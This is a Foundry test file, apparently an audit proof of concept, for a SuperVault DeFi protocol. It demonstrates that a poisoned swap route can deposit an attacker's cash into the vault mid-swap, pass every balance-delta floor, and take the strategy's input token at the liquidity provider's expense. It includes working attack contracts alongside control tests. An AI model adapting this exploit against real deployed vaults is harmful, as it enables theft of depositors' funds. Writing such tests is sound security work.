// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.30;

import { Test, Vm } from "forge-std/Test.sol";
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import { SafeERC20 } from "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";

import { SuperGovernor } from "../../../src/SuperGovernor.sol";
import { SuperVaultAggregator } from "../../../src/SuperVault/SuperVaultAggregator.sol";
import { ISuperVaultAggregator } from "../../../src/interfaces/SuperVault/ISuperVaultAggregator.sol";
import { SuperVault } from "../../../src/SuperVault/SuperVault.sol";
import { SuperVaultStrategy } from "../../../src/SuperVault/SuperVaultStrategy.sol";
import { SuperVaultEscrow } from "../../../src/SuperVault/SuperVaultEscrow.sol";
import { ISuperVaultStrategy } from "../../../src/interfaces/SuperVault/ISuperVaultStrategy.sol";
import { MockERC20 } from "../../mocks/MockERC20.sol";
import { MockUp } from "../../mocks/MockUp.sol";
import { MockSuperOracle } from "../../mocks/MockSuperOracle.sol";

import {
    ApproveAndSwapKyberSwapHook
} from "@superform-v2-core/src/hooks/swappers/kyberswap/ApproveAndSwapKyberSwapHook.sol";
import { IMetaAggregationRouterV2 } from "@superform-v2-core/src/vendor/kyberswap/IMetaAggregationRouterV2.sol";
import { ISuperHookSwap } from "@superform-v2-core/src/interfaces/ISuperHookSwap.sol";

/// @dev Stands in for Kyber's MetaAggregationRouterV2.swap with the semantics that matter here (verified by the
///      reviewer on the Base router 0x6131...37b5): the router pulls `desc.amount` of srcToken from the caller,
///      hands control to `callTarget` with `targetData`, and reports `returnAmount` as the dstToken BALANCE DELTA
///      of `desc.dstReceiver`, requiring it to be at least `desc.minReturnAmount`. Nothing checks WHERE that
///      balance came from.
contract MockKyberRouterReceiverDelta {
    using SafeERC20 for IERC20;

    function swap(IMetaAggregationRouterV2.SwapExecutionParams calldata execution)
        external
        payable
        returns (uint256 returnAmount, uint256 gasUsed)
    {
        IMetaAggregationRouterV2.SwapDescriptionV2 calldata desc = execution.desc;
        IERC20(address(desc.srcToken)).safeTransferFrom(msg.sender, execution.callTarget, desc.amount);
        uint256 before = desc.dstToken.balanceOf(desc.dstReceiver);
        (bool ok,) = execution.callTarget.call(execution.targetData);
        require(ok, "EXECUTOR_FAILED");
        returnAmount = desc.dstToken.balanceOf(desc.dstReceiver) - before;
        require(returnAmount >= desc.minReturnAmount, "Return amount is not enough");
        gasUsed = 0;
    }
}

/// @dev The next hop down the route: whatever the payload's `callTarget` is (a poisoned response), or a pool / hooked
///      token an honest route touches. It receives the input leg from the router. The three behaviours below are
///      the attack and its two controls.
contract RouteExecutor {
    using SafeERC20 for IERC20;

    enum Mode {
        HONEST, // pays the strategy for the input, 1:1
        POISONED_DEPOSIT, // pays nothing: deposits ITS OWN cash into the vault for ITSELF, which lands on the strategy
        PAYS_NOTHING // keeps the input and pays nothing (the floor must catch this)
    }

    SuperVault public immutable VAULT;
    IERC20 public immutable CASH;
    address public immutable ATTACKER;
    address public immutable STRATEGY;
    Mode public mode;
    uint256 public amount;

    constructor(SuperVault vault, IERC20 cash, address attacker, address strategy) {
        VAULT = vault;
        CASH = cash;
        ATTACKER = attacker;
        STRATEGY = strategy;
    }

    function set(Mode mode_, uint256 amount_) external {
        mode = mode_;
        amount = amount_;
    }

    /// @dev `targetData` of the route
    function run() external {
        if (mode == Mode.HONEST) {
            CASH.safeTransfer(STRATEGY, amount);
        } else if (mode == Mode.POISONED_DEPOSIT) {
            // SuperVault.deposit is permissionless and only behind the VAULT's own lock, which is not held here:
            // the strategy's executeHooks lock does not cover handleOperations4626Deposit.
            CASH.forceApprove(address(VAULT), amount);
            VAULT.deposit(amount, ATTACKER);
        }
        // PAYS_NOTHING: keep the input, pay nobody
    }
}

/// @title SuperVaultSwapReentrantDepositTest
/// @notice SUP-21772: a contract reached by a swap route can call SuperVault.deposit on the vault being traded, in the
///         same call frame. The deposit forwards the depositor's cash to the strategy, so the strategy's balance delta
///         (the only thing the swap hook and the router measure) clears both the router's minReturnAmount and the
///         strategy's expectedAssetsOrSharesOut floor, while the depositor is paid in shares and the input leg is gone.
///         Real executeHooks, real ApproveAndSwapKyberSwapHook; only the router and the route are mocked.
contract SuperVaultSwapReentrantDepositTest is Test {
    SuperGovernor internal superGovernor;
    SuperVaultAggregator internal aggregator;
    SuperVault internal vault;
    SuperVaultStrategy internal strategy;
    ApproveAndSwapKyberSwapHook internal hook;
    MockKyberRouterReceiverDelta internal router;
    RouteExecutor internal route;

    MockERC20 internal cash; // the vault asset, 6 decimals like USDC
    MockERC20 internal pt; // the input leg: a position token the strategy holds

    address internal sGovernor = makeAddr("sGovernor");
    address internal governor = makeAddr("governor");
    address internal treasury = makeAddr("treasury");
    address internal manager = makeAddr("manager");
    address internal lp = makeAddr("lp");
    address internal attacker = makeAddr("attacker");

    uint256 internal constant LP_DEPOSIT = 100_000e6;
    uint256 internal constant LEG = 100_000e18; // input leg, worth 100k cash at the fair price
    uint256 internal constant FLOOR = 99_000e6; // the OMS fair-anchored floor G (1% below fair)

    function setUp() public {
        cash = new MockERC20("USD Coin", "USDC", 6);
        pt = new MockERC20("Position Token", "PT", 18);

        superGovernor = new SuperGovernor(sGovernor, governor, governor, governor, governor, governor, treasury, false);
        address vaultImpl = address(new SuperVault(address(superGovernor)));
        address strategyImpl = address(new SuperVaultStrategy(address(superGovernor)));
        address escrowImpl = address(new SuperVaultEscrow());
        aggregator = new SuperVaultAggregator(address(superGovernor), vaultImpl, strategyImpl, escrowImpl);

        address upToken = address(new MockUp(address(this)));
        vm.startPrank(sGovernor);
        superGovernor.setAddress(superGovernor.UP(), upToken);
        superGovernor.setAddress(superGovernor.UPKEEP_TOKEN(), upToken);
        superGovernor.setAddress(superGovernor.SUPER_BANK(), makeAddr("superBank"));
        superGovernor.setAddress(superGovernor.SUPER_ORACLE(), address(new MockSuperOracle(1e18)));
        superGovernor.setAddress(superGovernor.SUPER_VAULT_AGGREGATOR(), address(aggregator));
        vm.stopPrank();

        vm.prank(manager);
        (address vaultAddress, address strategyAddress,) = aggregator.createVault(
            ISuperVaultAggregator.VaultCreationParams({
                asset: address(cash),
                name: "USDC SuperVault",
                symbol: "svUSDC",
                mainManager: manager,
                secondaryManagers: new address[](0),
                minUpdateInterval: 5,
                maxStaleness: 300,
                feeConfig: ISuperVaultStrategy.FeeConfig({
                    performanceFeeBps: 0, managementFeeBps: 0, recipient: manager
                })
            })
        );
        vault = SuperVault(vaultAddress);
        strategy = SuperVaultStrategy(payable(strategyAddress));

        // the LP funds the vault; the strategy also holds a position token (an earlier allocation) it now sells
        cash.mint(lp, LP_DEPOSIT);
        vm.startPrank(lp);
        cash.approve(address(vault), LP_DEPOSIT);
        vault.deposit(LP_DEPOSIT, lp);
        vm.stopPrank();
        pt.mint(address(strategy), LEG);

        // the real swap hook over a router with Kyber's return semantics; the hook is registered like any other
        router = new MockKyberRouterReceiverDelta();
        hook = new ApproveAndSwapKyberSwapHook(address(router), address(0), address(uint160(0xEEEE)));
        vm.prank(governor);
        superGovernor.registerHook(address(hook));

        // the route: callTarget of the payload, funded with the attacker's own cash (temporarily at risk, returned as
        // shares)
        route = new RouteExecutor(vault, IERC20(address(cash)), attacker, address(strategy));
        cash.mint(address(route), FLOOR);

        // Merkle validation is orthogonal to this finding (the leaf commits to the output token only, which is honest
        // here); the integration suite bypasses it the same way.
        vm.mockCall(
            address(aggregator), abi.encodeWithSelector(ISuperVaultAggregator.validateHook.selector), abi.encode(true)
        );
    }

    /*//////////////////////////////////////////////////////////////
                                 HELPERS
    //////////////////////////////////////////////////////////////*/

    /// @dev An OMS swap leg PT -> cash through the Kyber hook, dstReceiver = the strategy, minReturn = the floor
    function _args() internal view returns (ISuperVaultStrategy.ExecuteArgs memory args) {
        IMetaAggregationRouterV2.SwapDescriptionV2 memory desc;
        desc.srcToken = IERC20(address(pt));
        desc.dstToken = IERC20(address(cash));
        desc.dstReceiver = address(strategy);
        desc.amount = LEG;
        desc.minReturnAmount = FLOOR;
        IMetaAggregationRouterV2.SwapExecutionParams memory params = IMetaAggregationRouterV2.SwapExecutionParams({
            callTarget: address(route),
            approveTarget: address(router),
            clientData: "",
            desc: desc,
            targetData: abi.encodeCall(RouteExecutor.run, ())
        });
        bytes memory txData = abi.encodeCall(IMetaAggregationRouterV2.swap, (params));
        bytes memory data = hook.encodeSwapData(
            ISuperHookSwap.SwapHeader({
                inputToken: address(pt),
                outputToken: address(cash),
                inputAmount: LEG,
                outputQuote: LP_DEPOSIT,
                outputMin: FLOOR,
                usePrevHookAmount: false
            }),
            abi.encode(txData)
        );
        args.hooks = new address[](1);
        args.hooks[0] = address(hook);
        args.hookCalldata = new bytes[](1);
        args.hookCalldata[0] = data;
        args.expectedAssetsOrSharesOut = new uint256[](1);
        args.expectedAssetsOrSharesOut[0] = FLOOR; // the fair-anchored floor G
        args.globalProofs = new bytes32[][](1);
        args.strategyProofs = new bytes32[][](1);
    }

    function _execute() internal {
        ISuperVaultStrategy.ExecuteArgs memory args = _args(); // built first: the prank must reach the strategy
        vm.prank(manager);
        strategy.executeHooks(args);
    }

    function _vaultDepositsDuring(Vm.Log[] memory logs)
        internal
        view
        returns (uint256 count, uint256 assets, address to)
    {
        bytes32 sig = keccak256("Deposit(address,address,uint256,uint256)");
        for (uint256 i; i < logs.length; ++i) {
            if (logs[i].emitter == address(vault) && logs[i].topics[0] == sig) {
                ++count;
                to = address(uint160(uint256(logs[i].topics[2])));
                (assets,) = abi.decode(logs[i].data, (uint256, uint256));
            }
        }
    }

    /*//////////////////////////////////////////////////////////////
                                  TESTS
    //////////////////////////////////////////////////////////////*/

    /// @notice THE FINDING. The route pays nothing for the input leg; it deposits its own cash into the vault for the
    ///         attacker instead. The deposit forwards that cash to the strategy, so the hook's balance delta, the
    ///         router's minReturnAmount and the strategy's floor all pass. The attacker holds shares worth the deposit,
    ///         the input leg is gone, and the LP carries the loss: the whole leg, not the slippage budget.
    function test_PoisonedRoute_DepositMidSwap_PassesEveryFloor_LpLosesTheWholeLeg() public {
        route.set(RouteExecutor.Mode.POISONED_DEPOSIT, FLOOR);
        uint256 supplyBefore = vault.totalSupply();
        uint256 lpClaimBefore = vault.convertToAssets(vault.balanceOf(lp));
        assertEq(cash.balanceOf(address(strategy)), LP_DEPOSIT);
        assertEq(pt.balanceOf(address(strategy)), LEG);
        assertEq(vault.balanceOf(attacker), 0);

        vm.recordLogs();
        _execute(); // does NOT revert: every check passed
        (uint256 deposits, uint256 depositAssets, address depositTo) = _vaultDepositsDuring(vm.getRecordedLogs());

        // a Deposit was emitted by the vault being traded, inside executeHooks, in the same transaction
        assertEq(deposits, 1, "the vault accepted a deposit mid-swap");
        assertEq(depositAssets, FLOOR);
        assertEq(depositTo, attacker);

        // the strategy's cash went up by exactly the floor: that is what the hook measured and the router returned
        assertEq(cash.balanceOf(address(strategy)), LP_DEPOSIT + FLOOR, "delta == floor, so the floor passed");
        // but it was never paid for: the input leg left and the attacker's cash came back as shares
        assertEq(pt.balanceOf(address(strategy)), 0, "the input leg is gone");
        assertEq(pt.balanceOf(address(route)), LEG, "the route keeps it");
        assertEq(cash.balanceOf(address(route)), 0, "the attacker's cash is not spent, it is deposited");
        uint256 attackerShares = vault.balanceOf(attacker);
        assertGt(attackerShares, 0);
        assertEq(vault.totalSupply(), supplyBefore + attackerShares, "shares minted for the attacker");
        assertApproxEqAbs(vault.convertToAssets(attackerShares), FLOOR, 1, "redeemable for the deposit");

        // the LP's claim is unchanged in cash terms (the PPS has not been re-marked yet) ...
        assertEq(vault.convertToAssets(vault.balanceOf(lp)), lpClaimBefore);
        // ... but the assets behind the supply are now LP_DEPOSIT + FLOOR cash and NO position token, of which FLOOR
        // belongs to the attacker: the LP went from 100k cash + a 100k leg to 100k cash. The re-marked PPS books the
        // whole leg as the LP's loss, bounded by nothing in the swap hook or the strategy.
        uint256 assetsNow = cash.balanceOf(address(strategy)); // 199k, the leg is worth 0 to the vault now
        uint256 lpShareOfAssets = assetsNow * vault.balanceOf(lp) / vault.totalSupply();
        assertApproxEqAbs(lpShareOfAssets, LP_DEPOSIT, 1, "LP keeps only its cash: the leg (100k) is the loss");
        assertApproxEqAbs(assetsNow - lpShareOfAssets, FLOOR, 1, "the attacker owns the rest");
    }

    /// @notice CONTROL 1: the same poisoned route WITHOUT the deposit is caught, by the router's own return check first
    ///         and by the strategy's floor otherwise. The floor works against a short payout; it is the deposit that
    ///         defeats it.
    function test_Control_RouteThatPaysNothing_IsRefused() public {
        route.set(RouteExecutor.Mode.PAYS_NOTHING, 0);
        ISuperVaultStrategy.ExecuteArgs memory args = _args();
        vm.prank(manager);
        vm.expectRevert(ISuperVaultStrategy.OPERATION_FAILED.selector); // the router reverts "Return amount is not
        // enough"
        strategy.executeHooks(args);
        assertEq(pt.balanceOf(address(strategy)), LEG, "nothing moved");
        assertEq(vault.balanceOf(attacker), 0);
    }

    /// @notice CONTROL 2: an honest route pays the strategy for the leg and passes the same floor; the vault supply
    /// does not move. This is the only difference between an honest fill and the finding: where the cash came from,
    ///         which nothing on chain checks.
    function test_Control_HonestRoute_PaysTheStrategy_NoSupplyChange() public {
        route.set(RouteExecutor.Mode.HONEST, FLOOR);
        uint256 supplyBefore = vault.totalSupply();
        vm.recordLogs();
        _execute();
        (uint256 deposits,,) = _vaultDepositsDuring(vm.getRecordedLogs());
        assertEq(deposits, 0, "no deposit on an honest route");
        assertEq(vault.totalSupply(), supplyBefore);
        assertEq(cash.balanceOf(address(strategy)), LP_DEPOSIT + FLOOR, "the same delta the attack produced");
        assertEq(pt.balanceOf(address(strategy)), 0);
        assertEq(vault.balanceOf(attacker), 0);
    }

    /// @notice The locks that exist do not reach this path: the strategy's executeHooks is nonReentrant, but a nested
    ///         SuperVault.deposit only takes the VAULT's lock, which is free, and handleOperations4626Deposit only
    /// checks msg.sender == vault. Shown directly: a route that tries to re-enter executeHooks fails, one that deposits
    ///         succeeds.
    function test_Locks_ExecuteHooksIsLocked_DepositIsNot() public {
        // re-entering the strategy is refused ...
        ReenterExecuteHooks bad = new ReenterExecuteHooks(strategy);
        vm.mockCall(
            address(aggregator), abi.encodeWithSelector(ISuperVaultAggregator.validateHook.selector), abi.encode(true)
        );
        ISuperVaultStrategy.ExecuteArgs memory args = _args();
        // swap the route for one that re-enters: rebuild txData with callTarget = bad
        IMetaAggregationRouterV2.SwapDescriptionV2 memory desc;
        desc.srcToken = IERC20(address(pt));
        desc.dstToken = IERC20(address(cash));
        desc.dstReceiver = address(strategy);
        desc.amount = LEG;
        desc.minReturnAmount = 0;
        bytes memory txData = abi.encodeCall(
            IMetaAggregationRouterV2.swap,
            (IMetaAggregationRouterV2.SwapExecutionParams({
                    callTarget: address(bad),
                    approveTarget: address(router),
                    clientData: "",
                    desc: desc,
                    targetData: abi.encodeCall(ReenterExecuteHooks.run, (args))
                }))
        );
        args.hookCalldata[0] = hook.encodeSwapData(
            ISuperHookSwap.SwapHeader({
                inputToken: address(pt),
                outputToken: address(cash),
                inputAmount: LEG,
                outputQuote: 0,
                outputMin: 0,
                usePrevHookAmount: false
            }),
            abi.encode(txData)
        );
        args.expectedAssetsOrSharesOut[0] = 0;
        vm.prank(manager);
        vm.expectRevert(ISuperVaultStrategy.OPERATION_FAILED.selector); // ReentrancyGuard inside, surfaced as a failed
        // op
        strategy.executeHooks(args);
        // ... the deposit is not (the finding above)
        route.set(RouteExecutor.Mode.POISONED_DEPOSIT, FLOOR);
        _execute();
        assertGt(vault.balanceOf(attacker), 0);
    }
}

/// @dev A route that tries the obvious thing, re-entering executeHooks: the strategy's lock stops it
contract ReenterExecuteHooks {
    SuperVaultStrategy internal immutable STRATEGY;

    constructor(SuperVaultStrategy strategy) {
        STRATEGY = strategy;
    }

    function run(ISuperVaultStrategy.ExecuteArgs calldata args) external {
        STRATEGY.executeHooks(args);
    }
}
